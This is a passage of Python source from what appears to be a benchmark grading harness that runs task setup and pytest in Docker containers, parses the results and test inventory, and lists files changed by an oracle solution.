            f"printf 'GGATE_UNEXPECTED_PRESENT:%s\\n' {_shell_quote(p)} ;"
            for p in expect_absent
        )
        precheck = checks + " "
        # Wave 15 / Fix 1 guard (Docker backend, untested on this
        # VM — fail closed, do not rework): a joined precheck over
        # the safe bound cannot be exec'd (MAX_ARG_STRLEN 131,072;
        # dna-assembly's 1,549-path list joins to 193,264 bytes),
        # so refuse explicitly instead of letting Popen/Docker
        # fail opaquely. The chroot backend chunks the precheck
        # instead (see chroot_runner._run_expect_absent_precheck).
        # Wave 16 Q3 audit: this bound needs no NUL adjustment.
        # SAFE_CMD_BYTES is a conservative budget (half the kernel
        # limit), not an execve-acceptance guarantee, and the full
        # inner command is re-checked NUL-aware by
        # _check_argv_lengths in _docker_run before any exec.
        if len(precheck.encode("utf-8", "surrogatepass")) > SAFE_CMD_BYTES:
            raise RunnerError(
                "expect-absent precheck too long for the Docker "
                f"backend: {len(expect_absent)} paths join to "
                f"{len(precheck.encode('utf-8', 'surrogatepass'))} "
                f"bytes (safe bound {SAFE_CMD_BYTES}, kernel "
                f"MAX_ARG_STRLEN {MAX_ARG_STRLEN}); refusing to run "
                "this probe on the Docker backend"
            )
    inner = (
        precheck + setup_cmd + " ; GGATE_SETUP_RC=$? ; "
        "echo GGATE_SETUP_RC=$GGATE_SETUP_RC ; "
        "if [ $GGATE_SETUP_RC -ne 0 ]; then exit $GGATE_SETUP_RC ; fi ; "
        "python3 -m pytest /tests -v "
        f"--junitxml={JUNIT_PATH} -p no:cacheprovider 2>&1 ; "
        "GGATE_PYTEST_RC=$? ; echo GGATE_PYTEST_RC=$GGATE_PYTEST_RC ; "
        "exit $GGATE_PYTEST_RC"
    )
    rc, output = _docker_run(image_tag, task_dir, inner, timeout_s,
                             container_name=name)
    junit_text = None
    try:
        with tempfile.TemporaryDirectory() as td:
            junit_host = os.path.join(td, "junit.xml")
            proc = subprocess.run(
                ["docker", "cp", f"{name}:{JUNIT_PATH}", junit_host],
                capture_output=True, timeout=60,
            )
            if proc.returncode == 0 and os.path.exists(junit_host):
                with open(junit_host, encoding="utf-8",
                          errors="replace") as f:
                    junit_text = f.read()
    except Exception:  # noqa: BLE001 - JUnit is best-effort here
        junit_text = None
    finally:
        subprocess.run(["docker", "rm", "-f", name], capture_output=True,
                       timeout=60)

    result = base_probe_result(setup_cmd)
    result["log"] = output
    result["grading_mode"] = grading_mode
    result["native_preparation"] = {
        "mode": grading_mode,
        # "command" is the single command when exactly one exists,
        # else None; "commands" is the authoritative ordered list.
        "command": (data_generation_commands[0]
                    if data_generation_commands
                    and len(data_generation_commands) == 1 else None),
        "commands": list(data_generation_commands or []),
        "steps": [],
        "returncode": None,
        "status": ("skipped (frozen-input mode: data frozen at build)"
                   if grading_mode == "frozen"
                   else "skipped (no data generation to replay)"),
    }
    if rc == -1:
        result.update({
            "returncode": -1, "status": "timeout",
            "collection_status": "not_attempted",
            "setup_log": output,
        })
        return result
    m = re.search(r"GGATE_SETUP_RC=(\d+)", output)
    setup_rc = int(m.group(1)) if m else None
    if m:
        setup_log = output[:m.start()]
        pytest_output = output[m.end():]
    else:
        setup_log, pytest_output = output, ""
    result["setup_returncode"] = setup_rc
    result["setup_log"] = setup_log
    truncated, changed = _parse_stub_markers(setup_log)
    oracle_rc, mutation_rc = _parse_stub_stage_markers(setup_log)
    v_applied, v_changed, v_fallback, v_mutation_rc = \
        _parse_variant_markers(setup_log)
    meta = _parse_meta_markers(setup_log)
    result.update({
        "stub_truncated": truncated, "stub_changed_files": changed,
        "stub_oracle_rc": oracle_rc, "stub_mutation_rc": mutation_rc,
        "variant_applied": v_applied,
        "variant_changed_files": v_changed,
        "variant_fallback_files": v_fallback,
        "variant_mutation_rc": v_mutation_rc,
        "stub_kind": ("metadata"
                      if meta["metadata_changed_dirs"]
                      or meta["metadata_oracle_rc"] is not None
                      or meta["metadata_invalidated"] is not None
                      else "content" if truncated is not None else None),
        "metadata_changed_dirs": meta["metadata_changed_dirs"],
        "metadata_invalidated": meta["metadata_invalidated"],
        "metadata_oracle_rc": meta["metadata_oracle_rc"],
        "metadata_mutation_rc": meta["metadata_mutation_rc"],
        "metadata_getfacl_rc": meta["metadata_getfacl_rc"],
        "unexpected_present": _parse_absent_check(setup_log),
    })
    result["state_validated"] = not result["unexpected_present"]
    if setup_rc is None or setup_rc != 0:
        result.update({
            "returncode": rc, "status": "setup_failed",
            "collection_status": "not_attempted",
            "setup_status": "failed",
        })
        return result
    result["setup_status"] = "ok"
    junit = parse_pytest_junit(junit_text) if junit_text else None
    verbose = parse_pytest_verbose(pytest_output)
    verdicts = merge_verdicts(junit, verbose)
    status, collection_status = classify_pytest_run(
        rc, junit, verbose, pytest_output)
    result.update({
        "returncode": rc, "status": status,
        "collection_status": collection_status, "verdicts": verdicts,
        "test_ids": sorted(verdicts),
        "summary": run_summary(verdicts),
        "failures": (junit or {}).get("failures", {}),
    })
    # Inventory verification (Gate 1 re-run Q1): a run whose
    # collection is incomplete is not a valid grading run, even if
    # the classifier called it ok.
    expected = expected_test_inventory(
        _host_test_files(task_dir),
        tests_root=os.path.join(task_dir, "tests"))
    if expected:
        mismatch = check_inventory(result["test_ids"], expected)
        result["inventory_mismatch"] = mismatch
        if mismatch["missing"]:
            result["status"] = "collection_failed"
            result["collection_status"] = "failed"
    return result


def _host_test_files(task_dir: str) -> list[str]:
    """Host-side tests/**/*.py paths for inventory verification,
    discovered RECURSIVELY (matching ggate._test_files: nested
    test files are part of the grader — the old flat listdir made
    the inventory guard blind to them, lane 2 finding 6)."""
    tests_dir = os.path.join(task_dir, "tests")
    if not os.path.isdir(tests_dir):
        return []
    found: list[str] = []
    for root, dirs, files in os.walk(tests_dir):
        dirs.sort()
        for f in sorted(files):
            if f.endswith(".py"):
                found.append(os.path.join(root, f))
    return sorted(found)


def solution_touched_files(image_tag: str, task_dir: str,
                           timeout_s: int) -> tuple[list[str], dict]:
    """List files the oracle solution creates or modifies, via docker diff.

    Returns (touched, meta) where meta records the oracle exit code
    and whether the oracle succeeded (Gate 1 Q7: never inspect the
    diff of a failed oracle). The container name is unique per call
    (the old fixed name was unsafe for concurrent audits). Prefix
    filtering is path-component-aware. The skip list is deliberately
    narrow (inputs, caches, /proc, /sys, /dev only): a legitimate
    deliverable under /tmp, /var, /usr or /etc must NOT be silently
    excluded (Gate 1 Q7).
    """
    name = f"ggate-diff-{uuid.uuid4().hex[:12]}"
    subprocess.run(["docker", "rm", "-f", name], capture_output=True)
    try:
        rc, _out = _docker_run(
            image_tag, task_dir, "bash /ggate-task/solution.sh",
            timeout_s, container_name=name,
        )
        meta: dict = {"oracle_returncode": rc, "oracle_ok": rc == 0}
        if rc != 0:
            return [], meta
        proc = subprocess.run(
            ["docker", "diff", name], capture_output=True, text=True, timeout=120
        )
        touched = []
        skip_prefixes = (
            "/tests", "/ggate-task",
            "/proc", "/sys", "/dev", "/root/.cache", "/root/.pytest_cache",
        )
        for line in proc.stdout.splitlines():
            parts = line.split(None, 1)
            if len(parts) != 2:
                continue
            kind, path = parts
            if kind not in ("A", "C"):
                continue
            if _is_skipped_path(path, skip_prefixes):
                continue
            if "__pycache__" in path or path.endswith(".pyc"):
                continue
            if path.endswith("/"):
                continue
            touched.append(path)
        return touched, meta
    finally:
        subprocess.run(["docker", "rm", "-f", name], capture_output=True)


def solution_touched_metadata(image_tag: str, task_dir: str,
                              timeout_s: int) -> tuple[list[str], dict]:
    """Directories whose ACLs the oracle changes (metadata-only
    oracle effects, e.g. the acl task). NOT implemented for the Docker
    backend: `docker diff` does not report ACL changes, and there is
    no equivalent cheap snapshot. Returns ([], meta) with the
    limitation recorded, so the caller records explicit non-coverage
    instead of silently assuming no metadata effects. The chroot
    backend implements this (getfacl snapshot diff)."""
    return [], {
        "metadata_available": False,
        "reason": "metadata detection not implemented for the docker "
                  "backend (docker diff does not report ACL changes)",
    }
